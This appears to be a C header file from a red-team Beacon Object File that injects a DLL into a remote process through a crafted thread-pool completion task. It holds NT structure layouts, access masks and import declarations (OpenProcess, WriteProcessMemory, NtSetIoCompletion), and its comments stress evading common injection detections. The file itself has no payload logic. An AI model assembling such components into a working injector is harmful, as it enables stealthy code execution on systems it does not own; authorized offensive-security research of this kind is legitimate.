/* bofdefs.h — thread-pool TP_DIRECT remote DLL-injection BOF (the remote
 * counterpart that bof-src/poolexec deliberately leaves as a catalog pointer).
 *
 * Makes an EXISTING thread-pool worker in a remote process call LoadLibraryA on a
 * DLL path, by crafting an IO-completion TP_DIRECT task and posting it to the
 * target pool's completion port — no CreateRemoteThread / QueueUserAPC /
 * SetThreadContext, no shellcode. Clean-room from the public technique
 * description; see README.md for the honest, undetonated boundary.
 *
 * Win32/NT APIs are never linked — each is declared MODULE$Func and resolved by
 * the COFF loader (KERNEL32$…, NTDLL$…). Windows-x64 only; #else go()-stub so the
 * object builds cleanly off-Windows. AUTHORIZED RED-TEAM USE ONLY.
 */
#ifndef DLLPARTY_BOFDEFS_H
#define DLLPARTY_BOFDEFS_H

#ifdef _WIN32
#  define BEACON_IMPORT __declspec(dllimport)
#  define WINBOF_IMPORT __declspec(dllimport)
#else
#  define BEACON_IMPORT
#  define WINBOF_IMPORT
#endif

typedef unsigned long long u64;
typedef unsigned int       u32;
typedef unsigned short     u16;
typedef unsigned char      u8;

/* ---- Beacon API (subset) ------------------------------------------------- */
typedef struct {
    char *original;
    char *buffer;
    int   length;
    int   size;
} datap;

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR  0x0d

BEACON_IMPORT void  BeaconDataParse(datap *parser, char *buffer, int size);
BEACON_IMPORT int   BeaconDataInt(datap *parser);
BEACON_IMPORT char *BeaconDataExtract(datap *parser, int *size);
BEACON_IMPORT void  BeaconPrintf(int type, const char *fmt, ...);

#ifdef _WIN32

/* ---- NT / Win32 base types ---------------------------------------------- */
typedef void          *PVOID;
typedef void          *HANDLE;
typedef int            BOOL;
typedef long           NTSTATUS;
typedef unsigned long  DWORD;
typedef unsigned long  ULONG;
typedef ULONG         *PULONG;
typedef unsigned long long SIZE_T;
typedef SIZE_T        *PSIZE_T;
typedef unsigned short USHORT;
typedef unsigned char  UCHAR;
typedef unsigned short *PWSTR;

#define NT_SUCCESS(s)            (((NTSTATUS)(s)) >= 0)
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)

/* OpenProcess / DuplicateHandle access + option bits we use. */
#define PROCESS_DUP_HANDLE       0x0040
#define PROCESS_QUERY_INFORMATION 0x0400
#define PROCESS_VM_OPERATION     0x0008
#define PROCESS_VM_READ          0x0010
#define PROCESS_VM_WRITE         0x0020
#define PROCESS_ALL_ACCESS_LITE  (PROCESS_DUP_HANDLE | PROCESS_QUERY_INFORMATION | \
                                  PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_VM_WRITE)
#define DUPLICATE_SAME_ACCESS    0x00000002

#define MEM_COMMIT_RESERVE       0x3000
#define PAGE_READWRITE           0x04

/* SYSTEM_INFORMATION_CLASS / OBJECT_INFORMATION_CLASS / WORKERFACTORYINFOCLASS */
#define SystemHandleInformation      16   /* SYSTEM_HANDLE_INFORMATION           */
#define ObjectTypesInformation       3    /* OBJECT_TYPES_INFORMATION            */
#define WorkerFactoryBasicInformation 7   /* WORKER_FACTORY_BASIC_INFORMATION    */

typedef struct _UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING;

typedef struct _LIST_ENTRY {
    struct _LIST_ENTRY *Flink;
    struct _LIST_ENTRY *Blink;
} LIST_ENTRY;

/* SystemHandleInformation (class 16) — truncated-PID classic variant. */
typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO {
    USHORT UniqueProcessId;
    USHORT CreatorBackTraceIndex;
    UCHAR  ObjectTypeIndex;
    UCHAR  HandleAttributes;
    USHORT HandleValue;
    PVOID  Object;
    ULONG  GrantedAccess;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO;

typedef struct _SYSTEM_HANDLE_INFORMATION {
    ULONG NumberOfHandles;
    SYSTEM_HANDLE_TABLE_ENTRY_INFO Handles[1];
} SYSTEM_HANDLE_INFORMATION;

/* OBJECT_TYPES_INFORMATION / OBJECT_TYPE_INFORMATION — TypeIndex is a UCHAR field
 * since Win8, so we read it directly instead of guessing from a loop counter. */
typedef struct _OBJECT_TYPES_INFORMATION {
    ULONG NumberOfTypes;
} OBJECT_TYPES_INFORMATION;

typedef struct _GENERIC_MAPPING {
    ULONG GenericRead, GenericWrite, GenericExecute, GenericAll;
} GENERIC_MAPPING;

typedef struct _OBJECT_TYPE_INFORMATION {
    UNICODE_STRING TypeName;
    ULONG TotalNumberOfObjects;
    ULONG TotalNumberOfHandles;
    ULONG TotalPagedPoolUsage;
    ULONG TotalNonPagedPoolUsage;
    ULONG TotalNamePoolUsage;
    ULONG TotalHandleTableUsage;
    ULONG HighWaterNumberOfObjects;
    ULONG HighWaterNumberOfHandles;
    ULONG HighWaterPagedPoolUsage;
    ULONG HighWaterNonPagedPoolUsage;
    ULONG HighWaterNamePoolUsage;
    ULONG HighWaterHandleTableUsage;
    ULONG InvalidAttributes;
    GENERIC_MAPPING GenericMapping;
    ULONG ValidAccessMask;
    UCHAR SecurityRequired;
    UCHAR MaintainHandleCount;
    UCHAR TypeIndex;
    UCHAR ReservedByte;
    ULONG PoolType;
    ULONG DefaultPagedPoolCharge;
    ULONG DefaultNonPagedPoolCharge;
} OBJECT_TYPE_INFORMATION;

/* WORKER_FACTORY_BASIC_INFORMATION — we only name the two fields we read; the
 * trailing padding mirrors the published x64 layout so StartParameter sits at the
 * correct offset (0x50) regardless of which fields we touch. */
typedef struct _WORKER_FACTORY_BASIC_INFORMATION {
    u64   Timeout;            /* 0x00 LARGE_INTEGER                             */
    u64   RetryTimeout;       /* 0x08                                           */
    u64   IdleTimeout;        /* 0x10                                           */
    UCHAR Paused;             /* 0x18                                           */
    UCHAR TimerSet;
    UCHAR QueuedToExWorker;
    UCHAR MayCreate;
    UCHAR CreateInProgress;
    UCHAR InsertedIntoQueue;
    UCHAR Shutdown;
    UCHAR _pad0;
    ULONG BindingCount;       /* 0x20                                           */
    ULONG ThreadMinimum;      /* 0x24                                           */
    ULONG ThreadMaximum;      /* 0x28                                           */
    ULONG PendingWorkerCount; /* 0x2C                                           */
    ULONG WaitingWorkerCount; /* 0x30                                           */
    ULONG TotalWorkerCount;   /* 0x34                                           */
    ULONG ReleaseCount;       /* 0x38                                           */
    ULONG _pad1;              /* 0x3C                                           */
    u64   InfiniteWaitGoal;   /* 0x40                                           */
    PVOID StartRoutine;       /* 0x48                                           */
    PVOID StartParameter;     /* 0x50  <-- remote TP_POOL pointer               */
    HANDLE ProcessId;         /* 0x58                                           */
    SIZE_T StackReserve;      /* 0x60                                           */
    SIZE_T StackCommit;       /* 0x68                                           */
    NTSTATUS LastThreadCreationStatus; /* 0x70                                  */
} WORKER_FACTORY_BASIC_INFORMATION;

/* ---- imports (resolved MODULE$Func by the COFF loader) ------------------- */
WINBOF_IMPORT NTSTATUS NTDLL$NtQuerySystemInformation(ULONG cls, PVOID buf, ULONG len, PULONG ret);
WINBOF_IMPORT NTSTATUS NTDLL$NtQueryObject(HANDLE h, ULONG cls, PVOID buf, ULONG len, PULONG ret);
WINBOF_IMPORT NTSTATUS NTDLL$NtQueryInformationWorkerFactory(HANDLE h, ULONG cls, PVOID buf, ULONG len, PULONG ret);
WINBOF_IMPORT NTSTATUS NTDLL$NtSetIoCompletion(HANDLE port, PVOID keyCtx, PVOID apcCtx, NTSTATUS status, u64 info);
WINBOF_IMPORT void     NTDLL$RtlGetNtVersionNumbers(PULONG major, PULONG minor, PULONG build);

WINBOF_IMPORT HANDLE  KERNEL32$OpenProcess(DWORD access, BOOL inherit, DWORD pid);
WINBOF_IMPORT HANDLE  KERNEL32$GetCurrentProcess(void);
WINBOF_IMPORT BOOL    KERNEL32$DuplicateHandle(HANDLE srcProc, HANDLE src, HANDLE tgtProc, HANDLE *tgt, DWORD access, BOOL inherit, DWORD options);
WINBOF_IMPORT BOOL    KERNEL32$ReadProcessMemory(HANDLE h, PVOID base, PVOID buf, SIZE_T n, PSIZE_T read);
WINBOF_IMPORT BOOL    KERNEL32$WriteProcessMemory(HANDLE h, PVOID base, PVOID buf, SIZE_T n, PSIZE_T written);
WINBOF_IMPORT PVOID   KERNEL32$VirtualAllocEx(HANDLE h, PVOID addr, SIZE_T size, DWORD type, DWORD protect);
WINBOF_IMPORT BOOL    KERNEL32$CloseHandle(HANDLE h);
WINBOF_IMPORT PVOID   KERNEL32$GetModuleHandleA(const char *name);
WINBOF_IMPORT PVOID   KERNEL32$GetProcAddress(PVOID mod, const char *name);
WINBOF_IMPORT DWORD   KERNEL32$GetLastError(void);

/* HeapAlloc via the process heap for the big NtQuery buffers (no CRT malloc). */
WINBOF_IMPORT PVOID   KERNEL32$GetProcessHeap(void);
WINBOF_IMPORT PVOID   KERNEL32$HeapAlloc(PVOID heap, DWORD flags, SIZE_T n);
WINBOF_IMPORT BOOL    KERNEL32$HeapFree(PVOID heap, DWORD flags, PVOID p);

#endif /* _WIN32 */
#endif /* DLLPARTY_BOFDEFS_H */
